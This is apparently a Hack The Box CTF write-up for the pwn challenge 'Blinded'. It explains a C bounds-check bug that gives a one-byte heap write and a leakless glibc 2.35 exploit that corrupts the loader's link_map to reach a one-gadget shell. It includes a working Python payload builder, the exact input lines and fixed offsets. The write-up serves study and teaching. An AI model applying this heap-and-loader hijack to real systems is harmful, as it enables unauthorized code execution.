---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "hard"
status: Documents
date_started: 2026-08-17
date_completed: 2026-08-17
tags:
  - htb
  - challenge
---

# Blinded

## Overview

**Category:** pwn
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2026-08-17

> [!note] Challenge Scenario
>
> > Blinded — pwn, Insane. Author: 0xA5h.
> > You get one small primitive and no leaks. Prove you can see in the dark.
>
> English summary: A 64-bit ELF (PIE, Full RELRO, NX, glibc 2.35) offers a menu.
> Option 1 reaches a vulnerable function that grants a single, one-byte
> out-of-bounds write per call before freeing the chunk. Option 2 offers a
> "glimpse" — the `/proc/pid/maps` of a _separate, already-killed_ process, which
> under ASLR is non-transferable and therefore useless. The server
> (`server.py`) runs 32 iterations; each iteration spawns the binary with a
> **fresh random 32-char password** and **fresh ASLR**, and the exploit must
> print the correct password to stdout all 32 times. Only then does the server
> return the flag. Input is base64-encoded and the memory budget passed to the
> binary is `0x1000` (`./blinded 4096`).
>
> Goal: obtain code execution with **no leak** and survive fresh ASLR every round.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

### The binary and environment

- 64-bit ELF, PIE, Full RELRO, NX enabled.
- glibc 2.35 (Ubuntu 2.35-0ubuntu3.1); ships its own `libc.so.6` and
  `ld-2.35.so`; interpreter `./ld-2.35.so`.
- SHA256 of the official challenge archive (HTB challenge id 907), byte-identical
  to the local copy: `0ab27715947934d7be636865fecaf5e9a4795e7cde319d9922a1c6ef75df0809`.
- `server.py`: 32 rounds, each `./blinded 4096` with a fresh password file and
  fresh ASLR, running as user `ctf`. The exploit must echo the round's password.

### The vulnerability (chained relational comparison)

From `blinded.c`:

```c
size_t vuln() {
    size_t size; int i; char c;
    if (scanf("%zu %d %hhd", &size, &i, &c) < 3 || size > 0x3e8 || !(0 <= i < size))
        _exit(EXIT_FAILURE);
    char* ptr = malloc(size);
    ptr[i] = c;     // OOB write
    free(ptr);
    return size;
}
```

The intended bounds check `!(0 <= i < size)` does **not** mean
`!(0 <= i && i < size)`. Because relational operators are left-associative in C,
it parses as:

```
!((0 <= i) < size)
```

`(0 <= i)` evaluates to `0` or `1` (an `int`), which is then compared to `size`.
For any `size >= 2`, the expression `(0 <= i) < size` is always true, so its
negation is always false and the check never trips — **regardless of the value of
`i`**. Therefore `i` may be **any signed 32-bit integer**, positive or negative.

Each round thus provides:

- `malloc(size)` (with `2 <= size <= 0x3e8`),
- a single **arbitrary signed-int32-relative one-byte write** `ptr[i] = c`,
- then `free(ptr)` (the chunk is recycled).

`scanf("%zu %d %hhd", ...)` reads **three numbers per call**, so a single input
line can drive multiple `vuln()` iterations. A global budget `rem = 0x1000` is
decremented by `size` on each round, which bounds how much heap can be consumed.

### Why the leak is a decoy

Option 2 prints the maps of an already-terminated, different process. Under ASLR
those addresses do not correspond to the current process's mappings, so they
provide no usable base. This is a deliberate misdirection: the challenge name
"Blinded" signals that the intended solution is **leakless** — every write target
must be reachable at a **fixed offset from a known base**, exploiting the fact
that heap consumption is deterministic and the brk-heap ↔ mmap-loader distance is
constant on the target layout.

## Exploitation

The intended solution is a fully leakless heap exploit that corrupts the dynamic
loader's `link_map`. The core observations:

1. After `setup()` performs `free(malloc(0x800))`, the freed chunk consolidates
   with the top chunk, giving a clean, deterministic heap state.
2. With deterministic allocation sizes, every important structure — the
   `tcache_perthread_struct`, the top chunk, and eventually the loader-adjacent
   region — sits at a **constant offset** from the heap base, and the distance
   from the heap to the mmap'd loader is constant on the target layout. So even
   though ASLR randomizes the absolute base each round, the **relative** layout
   is fixed, and single-byte partial overwrites of pointer LSBs/MSBs are enough
   to steer allocations exactly where we need.

The chain has five stages.

### Stage 1 — tcache metadata overlap

The `tcache_perthread_struct` lives at the very start of the heap and contains
an `entries[]` array of per-size-class free-list heads. If we can make `malloc`
return a chunk whose user data overlaps `entries[]`, we gain control over where
subsequent allocations land.

- `malloc(830)` → size class index `tc_idx = (0x350 - 0x20) / 0x10 = 51`
  (`tcache[51]`).
- Obtain a working chunk via `malloc(10)`.
- Partial-overwrite the **LSB** of `entries[51]`: write `0x20` at `ptr[-968]`
  (i.e. `heap+0x228`, the LSB of `entries[51]`) so `entries[51]` now points
  **back into** the `entries` array itself.
- Forge a fake `0x421` chunk size at `heap+0x220` (write `0x21`, then `0x04`),
  clear its `fd`/`bk`, and set `PREV_INUSE` on the following chunk.
- Now `malloc(830)` returns `heap+0x220`, whose user data overlaps
  `tcache->entries[]`. From here we control the free-list heads and thus the
  landing address of any subsequent `malloc`.

### Stage 2 — jump into the loader-adjacent region

Reset the tcache counters/pointers so that the next large allocation is served
from the **top chunk**. By the deterministic consumed-heap arithmetic, the top
chunk now lands at a fixed offset `LADDR_OFFSET` from the base (into the region
adjacent to the loader's mappings).

- `malloc(820)` returns a pointer at `LADDR_OFFSET`; forge its `0x21` header.
- Subsequent `malloc(3)` calls repeatedly return that pointer, giving
  **byte-granular writes** directly into loader structures.

### Stage 3 — forge a fake Elf64_Sym

In loader-writable memory we build a fake `Elf64_Sym` whose `st_value` encodes
the one-gadget offset (`execve("/bin/sh")`), written byte-by-byte. The
`Elf64_Sym` layout is:

```
st_name  (4)  st_info (1)  st_other (1)  st_shndx (2)  st_value (8)  st_size (8)
```

The exploit writes `p64(0x19) + p64(0xD001200000020) + p64_signed(TARGET_SIGNED)`
at `FAKE_DYN_OFFSET + 0x1B8`. Here `TARGET_SIGNED = -0x146308` places `st_value`
at the one-gadget (`libc + 0xEBCF8`, given the server's `ld_base = libc_base +
0x232000`).

### Stage 4 — hijack l_info[DT_SYMTAB]

The critical write: with a **single-byte partial overwrite** we corrupt the libc
`link_map`'s `l_info[DT_SYMTAB]` (at offset `+0x70` in the `link_map`,
`SYMTAB_OFFSET = LADDR_OFFSET + 0x70`) so it points at the fake symbol table we
just forged. This makes the loader's symbol resolver read attacker-controlled
symbols.

### Stage 5 — trigger via \_IO_vtable_check -> \_dl_addr

The trigger is subtle and is the most instructive part of the challenge. We
write `0xFF` to the **MSB (byte 7)** of stdin's vtable pointer
(`STDIN_VTABLE_OFF + 7`). On the next `scanf`, glibc validates the (now
out-of-range) vtable:

- The bad vtable reaches `_IO_vtable_check` (`libio/vtables.c`).
- `_IO_vtable_check` calls `_dl_addr(_IO_vtable_check, ...)`.
- `_dl_addr` → `determine_info` (`elf/dl-addr.c:38-68`) dereferences
  `match->l_info[DT_SYMTAB]` and **iterates the (now fake) symbol table**
  _before_ it ever reaches the eventual `__libc_fatal`.
- Iterating the fake symbol uses our `st_value`, redirecting execution to the
  one-gadget → `execve("/bin/sh")`.

This is the non-obvious key insight: corrupting `DT_SYMTAB` is **not inert**. The
vtable-validation error path itself walks the symbol table, so the "abort" path
becomes the code-execution primitive.

### Finish — cat the password

After `execve`, the shell reads the remaining stdin, which contains
`cat password`. The password is printed, the server matches it, and after 32/32
successful rounds the server returns the flag. (On some hosts the one-gadget's
NULL `argv` requires a helper `/bin/sh`; on the author/remote layout a real
`dash` runs `cat password` directly.)

### Offsets and constants (author/server layout)

| Constant                | Value                            | Meaning                                                   |
| ----------------------- | -------------------------------- | --------------------------------------------------------- |
| `LADDR_OFFSET`          | `0x52E10`                        | Loader-region landing offset for the top-chunk allocation |
| `SYMTAB_OFFSET`         | `LADDR_OFFSET + 0x70`            | `l_info[DT_SYMTAB]` in the libc `link_map`                |
| `FAKE_DYN_OFFSET`       | `LADDR_OFFSET - 0xAA0`           | Base for the forged `Elf64_Sym`                           |
| `STDIN_VTABLE_OFF`      | `-360`                           | Offset from the loader chunk to stdin's vtable            |
| `TARGET_SIGNED`         | `-0x146308`                      | Fake `Sym.st_value` (one-gadget = `libc + 0xEBCF8`)       |
| Server layout invariant | `ld_base - libc_base = 0x232000` | Constant loader↔libc delta on the target                  |

### Payload builder

The exploit encodes every stage as `scanf`-friendly `size i c` triples. Multiple
triples per line drive multiple `vuln()` iterations from a single input line. The
exact input lines:

```
830 0 0 10 0 0 60 0 0
10 -968 32 10 -984 33 10 -983 4
10 56 0 10 64 0 50 65 0 10 66 0 10 67 0 10 68 0
10 72 33 10 104 49
10 73 0 10 74 0 10 75 0 10 76 0 10 77 0 10 78 0 10 79 0
830 0 0
10 -984 0 10 -983 0 10 -1404 1 10 -968 0 10 -967 18
820 -8 33
<24 lines: `3 <FAKE_DYN_OFFSET+0x1B8+i> <byte>` writing the fake Elf64_Sym>
3 <SYMTAB_OFFSET> 240
3 <STDIN_VTABLE_OFF+7> 255
cat password
```

Full builder:

```python
#!/usr/bin/env python3
import struct

LADDR_OFFSET   = 0x52E10
SYMTAB_OFFSET  = LADDR_OFFSET + 0x70
FAKE_DYN_OFFSET = LADDR_OFFSET - 0xAA0
STDIN_VTABLE_OFF = -360
TARGET_SIGNED  = -0x146308

def p64(x):
    return struct.pack('<Q', x & ((1 << 64) - 1))

def build_payload(command=b'cat password'):
    lines = [
        b'830 0 0 10 0 0 60 0 0',
        b'10 -968 32 10 -984 33 10 -983 4',
        b'10 56 0 10 64 0 50 65 0 10 66 0 10 67 0 10 68 0',
        b'10 72 33 10 104 49',
        b'10 73 0 10 74 0 10 75 0 10 76 0 10 77 0 10 78 0 10 79 0',
        b'830 0 0',
        b'10 -984 0 10 -983 0 10 -1404 1 10 -968 0 10 -967 18',
        b'820 -8 33',
    ]
    # Fake Elf64_Sym: st_name=0x19, st_info/other/shndx=0xD001200000020,
    # st_value=TARGET_SIGNED (one-gadget-relative), written byte-by-byte.
    symtab = p64(0x19) + p64(0xD001200000020) + struct.pack('<q', TARGET_SIGNED)
    for i, byte in enumerate(symtab):
        lines.append(f'3 {FAKE_DYN_OFFSET + 0x1B8 + i} {byte}'.encode())
    # Hijack l_info[DT_SYMTAB] with a single-byte partial overwrite (0xF0 = 240).
    lines.append(f'3 {SYMTAB_OFFSET} 240'.encode())
    # Corrupt MSB of stdin vtable -> _IO_vtable_check -> _dl_addr -> fake sym.
    lines.append(f'3 {STDIN_VTABLE_OFF + 7} 255'.encode())
    # After execve, the shell runs this line.
    lines.append(command)
    return b'\n'.join(lines) + b'\n'
```

### Remote driver usage

The driver builds the payload, base64-encodes it, sends menu choice `1`, sends
the length and the base64 blob, then reads the flag once 32/32 rounds pass.

```
python3 solve_remote_verified.py 154.57.164.82 31974
```

Against the remote instance (author constants, `ld_base - libc_base = 0x232000`)
the exploit passes all 32 rounds and the server returns the flag immediately.

### Pitfalls / environment notes (most valuable lesson)

A fixed-offset loader exploit is only meaningful on a **native** target with the
same loader↔libc placement. During verification:

- The supplied exploit initially "failed" locally with
  `Fatal error: glibc detected an invalid stdio handle` (an abort). The root
  cause was **not** the technique. The local Docker ran amd64 under Apple-Silicon
  Rosetta/QEMU, whose loader placement gives `ld - libc = 0xa2b000`. The fixed
  offsets missed the real loader structures, so the vtable-validation path fell
  through to `__libc_fatal` instead of hitting the fake symbol. **Never judge a
  fixed-offset loader exploit on an emulated host.**
- Reproduced on a full **native x86_64 QEMU VM** (Alpine kernel) where
  `ld - libc = 0x22a000`. Shifting the constants by `-0x8000`
  (`LADDR_OFFSET 0x52e10 → 0x4ae10`, `TARGET_SIGNED -0x146308 → -0x13e308`)
  launched `/bin/sh` at the one-gadget and printed the password 32/32.
  (BusyBox needed a static `/bin/sh` helper due to the NULL `argv` from the
  one-gadget.)
- Corroborated on a native **Ubuntu x86_64 VDS**: the default kernel
  `mmap_rnd_bits=32` randomizes the ld↔libc gap, so under `ADDR_NO_RANDOMIZE`
  the stable delta was `0x3c3000`; shifting the constants by `+0x191000` made
  real `dash` execute `cat password` and pass 32/32 (a real shell, not a helper).
- The **remote** instance uses the original author constants (server layout
  `ld - libc = 0x232000`) and returned the flag on the first run.

Key takeaway: for leakless loader-structure exploits, the loader↔libc delta is
the single most important environmental invariant. Emulation (Rosetta/QEMU-user)
and native-with-high-`mmap_rnd_bits` both change it, and each requires a constant
shift derived from the actual measured delta.

> [!info] Tools Used
>
> - `python3`
> - `objdump`
> - `docker`
> - `gdb`
> - `qemu-system-x86_64`

## Flag

`HTB{...}`
